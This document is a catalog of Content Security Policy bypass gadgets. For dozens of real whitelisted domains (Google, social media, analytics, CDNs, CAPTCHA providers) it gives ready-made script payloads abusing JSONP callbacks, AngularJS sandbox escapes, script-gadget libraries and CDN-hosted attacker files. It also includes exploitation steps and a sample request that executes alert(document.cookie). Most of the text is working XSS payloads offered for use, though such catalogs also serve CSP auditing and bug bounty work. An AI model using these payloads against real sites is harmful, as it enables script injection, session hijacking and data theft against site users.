# CSP Bypass Gadgets — Whitelisted Domain Payload Catalog

## Overview

CSP whitelist for 3rd-party domain → script exec vector when whitelisted hosts JSONP, bundled JS framework, or user-uploadable file storage. Attacker w/ HTML injection loads gadget from permitted domain.

> **Usage**: When CSP whitelists below domain, corresponding payload achieves JS exec despite policy.

## Indicators of Vulnerability

- CSP `script-src` or `default-src` includes broad 3rd-party domains
- Whitelisted domain hosts JSONP endpoint w/ `callback` param reflected verbatim
- Whitelisted domain serves AngularJS or framework w/ template eval
- Whitelisted domain = CDN/blob storage allowing arbitrary uploads

## Exploitation

1. Extract CSP: `curl -si https://target.example.com/ | grep -i content-security-policy`
2. List domains in `script-src` and `default-src`
3. Cross-reference catalog for matching gadget
4. Inject `<script>` payload at XSS injection point

---

## 1. JSONP Callback Injection

### Common Callback Param Names

`callback`, `cb`, `jsonp`, `jsonpCallback`, `_callback`, `cbfn`, `j`, `func`, `_jsonp`, `jsonCallback`, `onload`

### Google Domains

| Domain | Payload |
|--------|---------|
| `accounts.google.com` | `<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1337)"></script>` |
| `apis.google.com` | `<script src="https://apis.google.com/complete/search?client=chrome&q=x&callback=alert"></script>` |
| `clients1.google.com` | `<script src="https://clients1.google.com/complete/search?callback=alert&q=PIC&nolabels=t&client=youtube&ds=yt"></script>` |
| `clients6.google.com` | `<script src="https://clients6.google.com/drive/v2beta/files?callback=alert(1)"></script>` |
| `content.googleapis.com` | `<script src="https://content.googleapis.com/discovery/v1/apis?callback=alert(document.domain);var%20ignorethat="></script>` |
| `google.com` | `<script src="https://google.com/complete/search?client=chrome&jsonp=alert(1)"></script>` |
| `maps-api-ssl.google.com` | `<script src="https://maps-api-ssl.google.com/maps/api/js?callback=alert(1337)"></script>` |
| `maps.google.com` | `<script src="https://maps.google.com/maps/api/js?sensor=false&callback=alert(1)"></script>` |
| `maps.googleapis.com` | `<script src="https://maps.googleapis.com/maps/api/js?callback=alert(1337)"></script>` |
| `partner.googleadservices.com` | `<script src="https://partner.googleadservices.com/gampad/cookie.js?domain=x&callback=alert&client=ca-pub-3374367632700222"></script>` |
| `tagmanager.google.com` | `<script src="https://tagmanager.google.com/debug/api/vtinfo?gtm_auth=a-0uanYFkML7e3v7Vmxpwg&env_id=env-8&public_id=GTM-TWMCBFD&templates=&callback=alert"></script>` |
| `translate.google.com` | `<script src="https://translate.google.com/translate_a/element.js?cb=alert"></script>` |
| `translate.googleapis.com` | `<script src="https://translate.googleapis.com/$discovery/rest?version=v3&callback=alert();"></script>` |
| `www.google.com` | `<script src="https://www.google.com/complete/search?client=chrome&jsonp=alert(1)"></script>` |
| `www.googleapis.com` | `<script src="https://www.googleapis.com/books/v1/volumes?q=bug+bounty&callback=alert(1)"></script>` |
| `www.googletagmanager.com` | `<script src="https://www.googletagmanager.com/debug/api/vtinfo?gtm_auth=a-0uanYFkML7e3v7Vmxpwg&env_id=env-8&public_id=GTM-TWMCBFD&templates=&callback=alert"></script>` |

### Social Media and Content Platforms

| Domain | Payload |
|--------|---------|
| `api.twitter.com` | `<script src="https://api.twitter.com/1/statuses/oembed.json?url=https://x.com/jack/status/20&callback=alert"></script>` |
| `api.tumblr.com` | `<script src="https://api.tumblr.com/v2/blog/zoeappleseed.tumblr.com/posts/photo?tag=seed&offset=0&api_key=msIByDvkVk3gSr360nq2vmTkKIAvW4gNTB2dUYkvIO9NLwyxNy&jsonp=alert"></script>` |
| `api.flickr.com` | `<script src="https://api.flickr.com/services/feeds/photos_friends.gne?user_id=44979707@N00&friends=0&display_all=1&format=json&jsoncallback=alert"></script>` |
| `graph.facebook.com` | `<script src="https://graph.facebook.com/?id=1337&callback=alert"></script>` |
| `vimeo.com` | `<script src="https://vimeo.com/api/v2/video/1006042481.json?callback=alert"></script>` |
| `www.reddit.com` | `<script src="https://www.reddit.com/.json?limit=1&jsonp=alert"></script>` |
| `www.youtube.com` | `<script src="https://www.youtube.com/oembed?callback=alert(1)"></script>` |
| `api.stackexchange.com` | `<script src="https://api.stackexchange.com/2.2/me?callback=alert(1)-"></script>` |
| `api.github.com` | `<script src="https://api.github.com/search/code?callback=alert"></script>` |
| `wikipedia.org` | `<script src="https://en.wikipedia.org/w/api.php?action=opensearch&format=json&limit=5&callback=alert&search=renniepak"></script>` |

### Analytics, Ad Tech, and Marketing

| Domain | Payload |
|--------|---------|
| `api.mixpanel.com` | `<script src="https://api.mixpanel.com/track/?callback=alert(1337)"></script>` |
| `pubads.g.doubleclick.net` | `<script src="https://pubads.g.doubleclick.net/gampad/ads?gdfp_req=1&output=json_html&callback=alert&impl=fifs&json_a=1&..."></script>` |
| `mc.yandex.ru` | `<script src="https://mc.yandex.ru/watch/9528925/1?wmode=5&callback=alert"></script>` |
| `visitor-service.tealiumiq.com` | `<script src="https://visitor-service.tealiumiq.com/northwesternmutual/main/q?callback=alert(1)"></script>` |

### SaaS, CRM, and Business Tools

| Domain | Payload |
|--------|---------|
| `forms.hubspot.com` | `<script src="https://forms.hubspot.com/embed/v3/form/2059467/2e1a1b5b-27bb-447d-aac4-0b87c1e88fec?callback=alert"></script>` |
| `support.zendesk.com` | `<script src="https://support.zendesk.com/accounts/reminder?callback=alert(window.location)//"></script>` |
| `api.wordpress.org` | `<script src="https://api.wordpress.org/stats/plugin/1.0/?slug=x&callback=alert"></script>` |
| `www.microsoft.com` | `<script src="https://www.microsoft.com/en-us/research/wp-json?_jsonp=alert"></script>` |

### Other JSONP Domains

| Domain | Payload |
|--------|---------|
| `api.bing.com` | `<script src="https://api.bing.com/osjson.aspx?query=x&JsonType=callback&JsonCallback=alert"></script>` |
| `api.duckduckgo.com` | `<script src="https://api.duckduckgo.com/?q=x&callback=alert&format=json"></script>` |
| `api.ipify.org` | `<script src="https://api.ipify.org/?format=jsonp&callback=alert(1)//"></script>` |
| `dev.virtualearth.net` | `<script src="https://dev.virtualearth.net/REST/v1/Imagery/Metadata/Road?jsonp=alert(document.domain);//"></script>` |
| `ipinfo.io` | `<script src="https://ipinfo.io/?format=jsonp&callback=alert"></script>` |
| `nominatim.openstreetmap.org` | `<script src="https://nominatim.openstreetmap.org/search?q=&format=json&json_callback=alert"></script>` |
| `secure.gravatar.com` | `<script src="https://secure.gravatar.com/930fc2e7cd239606c398bff5b5fc12e7.json?callback=alert"></script>` |
| `translate.yandex.net` | `<script src="https://translate.yandex.net/api/v1.5/tr.json/detect?callback=alert"></script>` |

---

## 2. AngularJS Template Injection via CDN

### Sub-technique A: ng-on-error (Angular 1.8.x)

```html
<script src="https://[CDN]/angular.js"></script>
<div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">
```

Domains: `ajax.googleapis.com`, `cdn.jsdelivr.net`, `cdnjs.cloudflare.com`, `code.angularjs.org`, `unpkg.com`, `st3.zoom.us`

### Sub-technique B: ng-csp + ng-focus + orderBy (Angular 1.4-1.8)

```html
<body ng-app ng-csp>
<script src="https://[CDN]/angular.min.js"></script>
<input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
</body>
```

Domains: `gstatic.com`, `ssl.gstatic.com`, `s.ytimg.com`, `kendo.cdn.telerik.com`

### Sub-technique C: ng-csp + ng-repeat + $eval (Angular 1.2-1.5)

```html
<body ng-app ng-csp>
<script src="https://[CDN]/angular.min.js"></script>
<div ng-focus="x=$event;" id=f tabindex=0>foo</div>
<div ng-repeat="(key, value) in x.view">
  <div ng-if="key == 'window'">{{ [1].reduce(value.alert, 1); }}</div>
</div>
</body>
```

### Sub-technique D: $eval sandbox escape (Angular 1.5.x via Office 365 CDN)

```html
<script src=https://statics.teams.cdn.office.net/hashed/0.2-angular-jquery.min-eee9041.js></script>
<div ng-app>{{x={"n":"".constructor.prototype};x["n"].charAt=[].join;$eval("x=alert(1)");}}</div>
```

---

## 3. Arbitrary JS File Hosting on Whitelisted Domains

### jsdelivr GitHub Proxy

```html
<script src="https://cdn.jsdelivr.net/gh/ATTACKER_GITHUB_USER/REPO/payload.js"></script>
```

### jsdelivr Combine Endpoint

```html
<script src="https://cdn.jsdelivr.net/combine/gh/moment/moment@develop/min/moment.min.js,gh/ATTACKER_GITHUB_USER/REPO/payload.js"></script>
```

### Shopify CDN

```html
<script src="https://cdn.shopify.com/s/files/1/0714/7936/1848/files/payload.js"></script>
```

### Vercel Blob Storage

```html
<script src="https://udgnoz7mccyaowzp.public.blob.vercel-storage.com/payload.js"></script>
```

---

## 4. Google reCAPTCHA / gstatic Angular Bundle

```html
<script src='https://www.gstatic.com/recaptcha/about/js/main.min.js'></script>
<img src=x ng-on-error='$event.target.ownerDocument.defaultView.alert(1)'>
```

---

## 5. Google APIs googleapis.proxy.js onload Callback

```html
<script src="https://apis.google.com/js/googleapis.proxy.js?onload=alert"></script>
```

---

## 6. Google APIs document.write via iframe + JSONP

```html
<iframe id=x src="/%GG"></iframe>
<script src="https://apis.google.com/complete/search?client=chrome&q=<script>alert(document.domain)</script>&callback=x.contentDocument.write"></script>
```

---

## 7. HTMX Library Injection

```html
<script src="https://cdn.jsdelivr.net/npm/htmx.org"></script>
<any hx-trigger="x[1)}),alert(origin)//]">
```

---

## 8. Alpine.js Library Injection

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/alpinejs/3.10.5/cdn.min.js"></script>
<div x-init="alert(1)">
```

---

## 9. Hyperscript Library Injection

```html
<script src="https://unpkg.com/hyperscript.org"></script>
<x _="on load alert(1)">
```

---

## 10. JQuery + Bootstrap data-toggle XSS

```html
<script src="https://yandex.st/jquery/1.8.2/jquery.min.js"></script>
<script src="https://yandex.st/bootstrap/3.0.3/js/bootstrap.min.js"></script>
<button data-toggle="modal" data-target="$('head').html('<script>alert(1)</script>')">Test XSS</button>
```

---

## 11. Snapchat Tracker Path Traversal

```html
<script src="https://tr.snapchat.com/config/com/')%7Dcatch(e)%7B%7D%7D()%3balert(1)%2f%2f.js"></script>
```

---

## 12. Firebase JSONP Endpoint

```html
<script src="https://TARGET-DATABASE.firebaseio.com/.json?callback=alert(1)-"></script>
```

---

## 13. Onload Callback on Security / CAPTCHA Scripts

| Domain | Payload |
|--------|---------|
| `challenges.cloudflare.com` | `<script src="https://challenges.cloudflare.com/turnstile/v0/api.js?onload=alert"></script>` |
| `hcaptcha.com` | `<script src="https://hcaptcha.com/1/api.js?onload=alert&render=explicit"></script>` |
| `recaptcha.net` | `<script src="https://recaptcha.net/recaptcha/api.js?onload=alert"></script>` |
| `smartcaptcha.yandexcloud.net` | `<script src="https://smartcaptcha.yandexcloud.net/captcha.js?render=onload&onload=alert"></script>` |
| `commerce.coinbase.com` | `<script src="https://commerce.coinbase.com/v1/checkout.js?onload=alert"></script>` |

---

## Example Requests and Responses

```http
GET /vulnerable-page?q=<script+src="https://accounts.google.com/o/oauth2/revoke?callback=alert(document.cookie)"></script> HTTP/1.1
Host: target.example.com

GET /o/oauth2/revoke?callback=alert(document.cookie) HTTP/1.1
Host: accounts.google.com

HTTP/1.1 200 OK
Content-Type: application/javascript

alert(document.cookie)({"error":"token_revoked"})
```

## Quick-Reference: Domains by Organization

| Organization | Domains with Bypass Gadgets |
|--------------|-----------------------------|
| Google | `accounts.google.com`, `apis.google.com`, `clients1.google.com`, `gstatic.com`, `maps.googleapis.com`, `recaptcha.net`, `translate.google.com`, `www.googleapis.com`, `www.googletagmanager.com` |
| Microsoft | `dev.virtualearth.net`, `statics.teams.cdn.office.net`, `www.bing.com`, `www.microsoft.com` |
| CDN Providers | `cdn.jsdelivr.net`, `cdnjs.cloudflare.com`, `unpkg.com`, `cdn.bootcdn.net` |
| Cloudflare | `challenges.cloudflare.com`, `info.cloudflare.com` |

## Key Takeaways

- CSP whitelist for broadly-scoped 3rd-party domain = potential script exec vector. Whitelist only as strong as least-safe endpoint.
- JSONP `callback` reflection = most prevalent gadget; check on any whitelisted domain serving JSON APIs.
- CDNs serving user-controlled files (jsdelivr GitHub proxy, Shopify, Vercel Blob) → attacker-hosted payloads loadable from whitelisted origin.
- `onload` callback params on CAPTCHA/analytics scripts commonly overlooked.
